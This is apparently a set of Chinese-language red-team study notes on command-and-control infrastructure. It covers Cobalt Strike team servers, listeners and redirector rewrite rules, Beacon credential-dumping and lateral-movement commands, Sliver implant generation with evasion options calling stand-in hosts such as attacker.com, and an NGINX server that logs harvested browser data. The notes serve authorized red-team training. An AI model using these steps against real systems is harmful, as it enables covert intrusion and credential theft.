# C2 基础设施与命令控制

> 整合 CRTO I Ch1-2、CRTO II Ch2、个人工具笔记

---

## C2 基础概念

### 什么是红队？

红队是使用战术、技术和程序（TTPs）模拟真实世界威胁的过程，目标是衡量用于防御环境的用户、流程和技术的有效性。

**红队 vs 渗透测试：**
- 渗透测试：关注技术栈、识别漏洞、无特定目标
- 红队：有明确目标、模拟真实威胁、强调隐蔽性、最小权限原则

### 攻击生命周期

**Lockheed Martin 网络杀伤链（7 阶段）：**
1. 侦察（Reconnaissance）
2. 武器化（Weaponisation）
3. 投递（Delivery）
4. 利用（Exploitation）
5. 安装（Installation）
6. 命令与控制（C2）
7. 目标行动（Actions on Objectives）

**Mandiant 定向攻击生命周期（8 阶段）：**
1. 初始侦察 → 2. 初始入侵 → 3. 建立立足点 → 4. 权限提升 → 5. 内部侦察 → 6. 横向移动 → 7. 维持存在 → 8. 完成任务

### OPSEC 行动安全

- 每一步行动都会留下痕迹
- 红队应假设蓝队和对手都比自己强
- "最小权限原则"（PoLP）：只获取必要权限
- 五个步骤：识别关键信息 → 分析威胁 → 分析漏洞 → 评估风险 → 应用对策

### Cobalt Strike 基础

**启动 Team Server：**
```bash
# 在 tmux 会话中运行，防止 SSH 断开时进程关闭
./teamserver <IP> <Password> <Malleable_C2_Profile>
```

**监听器类型：**
- **出口监听器（Egress）**：HTTP/S、DNS
- **点对点监听器（P2P）**：SMB、TCP

**HTTP 监听器：**
- Beacon 通过 HTTP GET/POST 收发 C2 消息
- 需配置 HTTP Hosts（IP/域名）

**DNS 监听器：**
- 通过 A/AAAA/TXT 记录收发数据
- 默认使用 TXT 记录（承载数据最多）
- 需配置 NS 记录指向 Team Server

**SMB 监听器：**
- 命名管道通信，默认管道名 `\\.\pipe\msagent_<hex>`
- OPSEC：默认管道名已被大量签名，应模拟常见应用管道名

**TCP 监听器：**
- 绑定指定端口，可限制仅 localhost

**Pivot 监听器：**
- 在现有 Beacon 上创建（beacon_reverse_tcp）
- 让现有 Beacon 绑定端口，新 Beacon 发起连接

### Beacon 载荷格式

| 格式 | 说明 |
|------|------|
| HTML Application | HTA 文件（x86 only） |
| MS Office Macro | VBA 代码（x86/x64） |
| Stager Payload | C/C#/PowerShell/Python/VBA stager |
| Stageless Payload | 无阶段载荷（EXE/DLL/shellcode/PS） |
| Windows Stager | 预编译 EXE/Service EXE/DLL |
| Windows Stageless | 预编译无阶段载荷 |

### 常见 C2 框架

| 类型 | 框架 |
|------|------|
| 免费 | Metasploit, Armitage, PowerShell Empire/Starkiller, Covenant, Sliver |
| 付费 | Cobalt Strike, Brute Ratel |
| 参考 | [C2 Matrix](https://howto.thec2matrix.com/) |

### 以服务运行 Team Server

```ini
# /etc/systemd/system/teamserver.service
[Unit]
Description=Cobalt Strike Team Server
After=network.target
StartLimitIntervalSec=0

[Service]
Type=simple
Restart=always
RestartSec=1
ExecStart=/home/attacker/cobaltstrike/teamserver 10.10.5.50 Password! c2-profiles/normal/webbug.profile

[Install]
WantedBy=multi-user.target
```

---

## C2 Infrastructure 深度

### 纵深防御（Defence in Depth）

- 多层保护机制叠加：一个失效，其他后备
- 风险场景：未认证后门（web shell/SOCKS代理）、未加密通道（netcat）、C2服务器被攻陷（Cobalt Strike RCE）

### 基础设施设计

**安全 C2 架构（Tim MalcomVetter 模型）：**

```
┌─────────────────┐     SSH/VPN隧道      ┌─────────────────┐     HTTPS(443)      ┌─────────────────┐
│  模拟攻击区      │ ◄────────────────── │   重定向器       │ ◄────────────────── │   受害者网络     │
│  (Team Server)  │                      │   (Apache)       │                      │                 │
│  本地部署        │                      │   云 VM/CDN      │                      │  加密流量出口   │
└─────────────────┘                      └─────────────────┘                      └─────────────────┘
```

**关键原则：**
1. C2 服务器不应有来自互联网的直接入站访问
2. C2 服务器的密钥/凭据不应出现在重定向器上
3. 重定向器上不存储数据，流量仅通过它传输
4. 重定向器可以是 VM，也可以是 CDN/AWS Lambda/Azure Functions/CloudFlare Workers

**网络隔离示例（Snap Labs）：**
- 受害者网络 → 仅 HTTPS 443 → 公共区域
- 攻击区 → 仅 SSH 22 → 公共区域
- 公共区域无法主动发起连接到任一区域

### Apache 安装与配置

```bash
sudo apt install apache2
sudo a2enmod ssl rewrite proxy proxy_http

# 启用 HTTPS
sudo rm /etc/apache2/sites-enabled/000-default.conf
sudo ln -s ../sites-available/default-ssl.conf /etc/apache2/sites-enabled/
sudo systemctl restart apache2
```

### SSL 证书生成

```bash
# 生成自签名证书
openssl req -new -newkey rsa:4096 -x509 -sha256 -days 365 -nodes \
  -out public.crt -keyout private.key

# 生成 CSR（提交给受信任 CA）
openssl req -new -key private.key -out acme.csr
```

**重要字段：** Common Name 应为公共 IP 或 FQDN

### Java KeyStore

```bash
# 创建 PKCS12 密钥库
openssl pkcs12 -export -in public.crt -inkey private.key \
  -out keystore.p12 -name "cobaltstrike"

# 转换为 JKS
keytool -importkeystore -srckeystore keystore.p12 \
  -srcstoretype pkcs12 -destkeystore cobaltstrike.store \
  -deststoretype JKS
```

### HTTPS Listener 配置

在 Malleable C2 Profile 中：
```
https-certificate {
    set keystore "cobaltstrike.store";
    set password "your_password";
}
```

### SSH 隧道

```bash
# 建立从 C2 到重定向器的 SSH 隧道
# C2 服务器上执行（方向：C2 → Redirector）
ssh -N -R 0.0.0.0:8443:localhost:443 user@redirector-ip

# 使用 autossh 保持隧道稳定
autossh -M 0 -N -R 0.0.0.0:8443:localhost:443 \
  -o "ServerAliveInterval 30" \
  -o "ServerAliveCountMax 3" \
  user@redirector-ip
```

### .htaccess 重写规则

**基础阻止规则：**
```apache
RewriteEngine on
# 阻止 curl/wget
RewriteCond %{HTTP_USER_AGENT} curl|wget [NC]
RewriteRule .* - [F]
```

**User Agent 规则：**
```apache
# 仅允许特定 UA
RewriteCond %{HTTP_USER_AGENT} "Windows NT 10.0" [NC]
RewriteRule .* https://localhost:8443/win-payload [P]
```

**Cookie 规则：**
```apache
# 仅当存在特定 Cookie 时代理
RewriteCond %{HTTP_COOKIE} TestCookie [NC]
RewriteRule .* https://localhost:8443/cookie-test [P]
```

**URI / Query 规则（精确匹配 C2 Profile）：**
```apache
RewriteEngine on

# Payload 下载
RewriteCond %{REQUEST_URI} win-payload [NC]
RewriteRule .* https://localhost:8443%{REQUEST_URI} [P]

# C2 GET 请求
RewriteCond %{REQUEST_URI} __utm.gif [NC]
RewriteCond %{QUERY_STRING} utmac=UA-2202604-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US&utmcc=__utma [NC,OR]

# C2 POST 请求（带通配符）
RewriteCond %{QUERY_STRING} utmac=UA-220(.*)-2&utmcn=1&utmcs=ISO-8859-1&utmsr=1280x1024&utmsc=32-bit&utmul=en-US&utmcc=__utma [NC]
RewriteRule .* https://localhost:8443%{REQUEST_URI} [P]

# 捕获所有 → 禁止
RewriteRule .* - [F]
```

### cs2modrewrite 自动生成

```bash
python3 cs2modrewrite.py \
  -i webbug_getonly.profile \
  -c https://localhost:8443 \
  -r https://www.google.com/ \
  -o webbug_getonly_htaccess
```

**参数说明：**
- `-i`：Malleable C2 配置文件
- `-c`：Team Server 位置
- `-r`：无效流量重定向 URL
- `-o`：输出文件

### C2 弹性（C2 Resiliency）

**主机轮换策略：**
| 策略 | 说明 |
|------|------|
| round-robin | 按顺序循环 |
| random | 随机选择 |
| failover | 故障转移（连续失败 N 次后切换） |
| rotate | 定时轮换（按时间长度切换） |

**多重定向器配置：**
- 在 Listener HTTP Hosts 中添加多个重定向器 IP
- Beacon 签到失败后自动切换到备用主机
- 可配合不同轮换策略用于短程和长程 C2

### Beacon Staging

**Staged vs Stageless：**
- Staged：stager 下载完整 payload（OPSEC 较差）
- Stageless：完整 payload 直接执行

**Staging URI 校验和：**
- x86 staging: URI 字符十进制和 ÷ 256 余数 = 92
- x64 staging: URI 字符十进制和 ÷ 256 余数 = 93

**安全加固：**
```
# 完全禁用 staging
set host_stage "false";
```

### External C2

**架构：**
```
Team Server ←→ Controller ←→ Client ←→ Beacon
    (TCP:2222)    (任意协议)    (SMB命名管道)
```

**工作原理：**
1. External C2 Listener 在 Team Server 暴露端口（默认 2222）
2. 第三方 Controller 通过 TCP 连接交换数据
3. Controller 与 Client 通过任意协议通信（HTTP/DNS/SSH/FTP 等）
4. Client 加载 SMB Beacon 到内存并连接命名管道

**实现库：**
- [external_c2_framework](https://github.com/Und3rf10w/external_c2_framework)（Python）
- [ExternalC2.NET](https://github.com/rasta-mouse/ExternalC2.NET)（.NET）
- [external_c2](https://github.com/outflanknl/external_c2)（C++）

---

## Cobalt Strike 基础操作

### Beacon 常用命令

```bash
# 基础
sleep 5                          # 设置心跳为 5 秒
sleep 0                          # 交互模式（心跳为0，注意OPSEC）
pwd                              # 当前工作目录
cd <path>                        # 切换目录
ls                               # 列出文件

# 进程管理
ps                               # 列出进程
getuid                           # 当前用户
getsystem                        # 尝试提升到 SYSTEM
steal_token <PID>                # 窃取令牌
rev2self                         # 放弃模拟
make_token <DOMAIN\user> <pass>  # 使用明文密码创建令牌

# 网络
net view                         # 显示内网主机
portscan <target>                # 端口扫描
socks <port>                     # 启动 SOCKS 代理
rportfwd <localport> <host> <port>  # 反向端口转发

# 文件操作
download <file>                  # 下载文件
upload <local> <remote>          # 上传文件

# Shell
shell <cmd>                      # 执行 cmd 命令
powershell <cmd>                 # 执行 PowerShell
execute <program>                # 执行程序
run <program>                    # 执行程序（无输出）

# 凭据
hashdump                         # 转储密码哈希
mimikatz <command>               # 执行 Mimikatz 命令
dcsync <domain> <user>           # DCSync 攻击
logonpasswords                   # 转储登录凭据

# 横向移动
jump psexec <target> <listener>  # PsExec 横向
jump winrm <target> <listener>   # WinRM 横向
remote-exec wmi <target> <cmd>   # WMI 远程执行
```

### MSF & CS 联动

**CS 传递会话至 MSF：**
```bash
# MSF 端：
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST <IP>
set LPORT 8080
run

# CS 端：建立外部监听器 → 发送会话至该监听器
```

**MSF 传递会话至 CS：**
```bash
# CS 端：建立 HTTP 监听器

# MSF 端：
use exploit/windows/local/payload_inject
set payload windows/meterpreter/reverse_http
set lhost <CS_Server_IP>
set lport 4444
set DisablePayloadHandler True
set PrependMigrate True
set session <id>
run
```

---

## Sliver C2 框架

### 服务器命令

```bash
sliver > exit                      # 退出
sliver > help [command]            # 帮助
sliver > update                    # 检查更新
sliver > operators                 # 管理操作员
sliver > armory search [regex]     # 搜索扩展
sliver > armory install [name]     # 安装扩展
```

### 监听器配置

**MTLS 监听器：**
```bash
sliver > mtls --lport 8888 --lhost 0.0.0.0 --persistent
```

**HTTP/HTTPS 监听器：**
```bash
# HTTP
sliver > http --lport 80 --lhost 0.0.0.0 --domain evil.com --website blog --persistent

# HTTPS（Let's Encrypt）
sliver > https --lport 443 --lhost 0.0.0.0 --domain evil.com --website corp \
         --lets-encrypt --persistent

# HTTPS（自定义证书）
sliver > https --lport 443 --cert /path/cert.pem --key /path/key.pem --persistent
```

**DNS 监听器：**
```bash
sliver > dns --lport 53 --lhost 0.0.0.0 --domain evil.com --persistent
```

**WireGuard 监听器：**
```bash
sliver > wg --lport 53 --lhost 0.0.0.0 --key-port 1337 --nport 8888 --persistent
sliver > wg-config --save client.conf
```

**分阶段监听器：**
```bash
sliver > stage-listener --url tcp://192.168.1.10:8080 --profile my-profile --prepend-size
sliver > stage-listener --url https://stager.evil.com --profile my-profile \
         --cert cert.pem --key key.pem --compress gzip --aes-encrypt-key "mykey"
```

### Payload 生成

**基本生成：**
```bash
# Windows
sliver > generate --mtls attacker.com --os windows --arch amd64 --save implant.exe

# Linux
sliver > generate --mtls attacker.com --os linux --arch amd64 --save implant

# 多 C2 通道
sliver > generate --mtls primary.com,backup.com --http http1.com,http2.com --dns dns.com
```

**高级选项：**
```bash
# 执行限制
sliver > generate --mtls attacker.com --limit-datetime "2023-12-31T23:59:59Z"
sliver > generate --mtls attacker.com --limit-hostname "DESKTOP-*"
sliver > generate --mtls attacker.com --limit-username "admin"
sliver > generate --mtls attacker.com --limit-domainjoined
sliver > generate --mtls attacker.com --limit-fileexists "C:\\windows\\system32\\license.rtf"

# 输出格式
sliver > generate --mtls attacker.com --format shared --save implant.dll     # DLL
sliver > generate --mtls attacker.com --format service --save implant.exe    # 服务
sliver > generate --mtls attacker.com --format shellcode --save implant.bin  # Shellcode

# 规避特性
sliver > generate --mtls attacker.com --evasion --skip-symbols
sliver > generate --mtls attacker.com --traffic-encoders "gzip,base64"

# DNS Canary
sliver > generate --mtls attacker.com --canary detect.attacker.com

# 连接策略
sliver > generate --mtls attacker.com,badattacker.com --strategy rd  # 随机域
```

**使用 Profiles：**
```bash
sliver > profiles new                    # 创建新配置
sliver > profiles                        # 列出配置
sliver > profiles generate --name my-profile --save implant.exe  # 生成
```

### 会话与信标管理

```bash
sliver > sessions                        # 列出所有会话
sliver > sessions --interact [id]        # 交互
sliver > sessions --kill [id]            # 终止
sliver > sessions prune                  # 清理死亡会话

sliver > beacons                         # 列出信标
sliver > beacons watch                   # 监控信标
sliver > beacons prune                   # 清理过期信标

sliver > use sessions --name [name]      # 切换活跃会话
sliver > use beacons --name [name]       # 切换活跃信标
```

### OPSEC 最佳实践

1. **使用多种 C2 通道**：MTLS + HTTP + DNS
2. **限制植入执行**：时间/主机名/用户名/域加入/文件存在
3. **使用 Canary 检测**：DNS canary 检测分析环境
4. **启用规避特性**：`--evasion --skip-symbols`
5. **流量编码**：`--traffic-encoders gzip,base64`
6. **保存常用配置到 profiles**
7. **使用真实网站内容增加可信度**

### Sliver 高级工作流

```bash
# 1. 创建逼真网站
sliver > websites add-content --website corp --web-path / --content ./real-site/

# 2. HTTPS 监听器（Let's Encrypt）
sliver > https --lport 443 --domain corp-legit.com --website corp --lets-encrypt --persistent

# 3. 高级植入
sliver > generate --http corp-legit.com --canary detect.attacker.com \
         --limit-datetime "2023-12-31T23:59:59Z" --evasion --skip-symbols \
         --traffic-encoders gzip,base64 --save implant.exe

# 4. 自动反应
sliver > reaction set --event session-connected --command "run getsystem; run getprivs"

# 5. 威胁监控
sliver > monitor start
```

---

## Frida 使用速查

```bash
# 列出所有安装的应用
frida-ps -Uai

# 只看正在运行的应用
frida-ps -Ua

# Hook 指定应用
frida -U -n "应用名称" -l hook.js

# 在模拟器中 Hook
frida -U -n "应用名称" --realm emulated -l demo.js
```

### Frida 环境安装

```bash
pip install frida==16.1.7
pip install frida-tools==12.3.0

# Android 架构确认
adb shell getprop ro.product.cpu.abi

# 下载对应架构的 frida-server
# https://github.com/frida/frida/releases

# 推送到设备
adb push frida-server-16.1.7-android-x86_64 /data/local/tmp/frida
adb shell
cd /data/local/tmp/ && chmod +x frida
```

---

## Yakit 代码片段

### 自动请求 Flask 解密数据包

```javascript
hijackHTTPRequest = func(isHttps, url, req, forward, drop) {
    if str.Contains(string(req), "/*") {
        body_str = string(poc.GetHTTPPacketBody(req))
        decrypt, err = poc.Post(
            "http://127.0.0.1:5000/decrypt",
            poc.https(false),
            poc.postData("data=%v" % codec.EncodeUrl(body_str)),
            poc.header("Content-Type", "application/x-www-form-urlencoded")
        )
        data = decrypt.GetBody()
        req = str.ReplaceAll(req, body_str, data)
        forward(poc.FixHTTPRequest(req))
    }
}
```

---

## 云服务搭建

### Docker 环境（OpenResty）

```bash
curl -fsSL https://get.docker.com -o get-docker.sh
sudo sh get-docker.sh
sudo systemctl start docker
sudo systemctl enable docker

docker pull openresty/openresty
docker run -d --name openresty -p 65500:80 openresty/openresty
```

### NGINX 配置（信息收集服务器）

```nginx
server {
    listen       80;
    server_name  localhost;
    access_log /web/access.log;
    error_log /web/error.log;
    location / {
        root   /usr/local/openresty/nginx/html;
        index  index.html index.htm;
        # CORS
        add_header 'Access-Control-Allow-Origin' '*' always;
        add_header 'Access-Control-Allow-Methods' 'GET, POST, OPTIONS' always;
        add_header 'Access-Control-Allow-Headers' 'DNT,User-Agent,Keep-Alive,Content-Type,Authorization' always;
        access_by_lua_block {
            local method = ngx.req.get_method()
            if method == "POST" then
                ngx.req.read_body()
                local body_data = ngx.req.get_body_data()
                if body_data then
                    local file = io.open("/web/get_info.txt", "a")
                    file:write(body_data, "\n")
                    file:close()
                end
            elseif not uri:match("%.js$") then
                return ngx.redirect("http://www.baidu.com")
            end
        }
    }
}
```

### BeEF 搭建

```bash
git clone https://github.com/beefproject/beef
# 修改 config.yaml: 用户名密码、JS 文件名、端口号
docker build -t beef .
docker run -p 3000:3000 -p 6789:6789 -p 61985:61985 -p 61986:61986 --name beef beef
# 访问 http://xxxxx:3010/ui/authentication
```

---

## 垃圾代码生成 / 环境工具

### Osmedeus 自动化侦察

```bash
curl -fsSL https://www.osmedeus.org/install.sh | bash
osmedeus install workflow https://github.com/osmedeus/osmedeus-workflow.git
osmedeus health
osmedeus serve                     # GUI 启动
osmedeus config view server.username  # 获取凭据
osmedeus scan -f general -t target.com
```

### 常用工具一键安装

```bash
sudo apt install dirsearch nuclei

# xray
wget https://github.com/chaitin/xray/releases/download/1.9.11/xray_linux_amd64.zip
unzip xray_linux_amd64.zip && mv xray_linux_amd64 xray

# observer_ward
wget https://github.com/emo-crab/observer_ward/releases/download/v2026.1.13/observer-ward_v2026.1.13_x86_64-unknown-linux-musl.deb
sudo apt install ./observer-ward_v2026.1.13_x86_64-unknown-linux-musl.deb

# rad
wget https://github.com/chaitin/rad/releases/download/1.0/rad_linux_amd64.zip
unzip rad_linux_amd64.zip && mv rad_linux_amd64 rad
```

### PYTHON 环境配置

```bash
# ddddocr 验证码识别
pip install ddddocr
# Windows 报错时安装 VC++ Redist: https://aka.ms/vc14/vc_redist.x64.exe

# ddddocr-fastapi
git clone https://github.com/sml2h3/ddddocr-fastapi.git
cd ddddocr-fastapi && pip install -r requirements.txt
uvicorn app.main:app --reload
```
